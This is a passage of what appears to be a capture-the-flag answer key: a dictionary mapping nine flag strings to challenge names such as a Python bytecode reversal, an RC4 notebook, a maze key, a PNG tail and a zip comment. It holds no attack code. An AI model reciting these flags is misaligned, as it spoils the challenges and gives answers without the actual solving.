    "flag{pyc_wh1sp3r_ok}": "rev_pyc_whisper",
    "flag{rc4_n0teb00k}": "rev_rc4_notebook",
    "flag{m4z3_p4th_0k}": "rev_maze_key",
    "flag{l4y3r_by_l4y3r}": "rev_base64_loop",
    "flag{png_t4il_s3cr3t}": "misc_png_tail",
    "flag{zero_w1dth_0k}": "misc_zero_width",
    "flag{brainfuck_0k}": "misc_brainfuck",
    "flag{morse0k}": "misc_morse_audio",
    "flag{zip_c0mm3nt_0k}": "misc_zip_note",
}
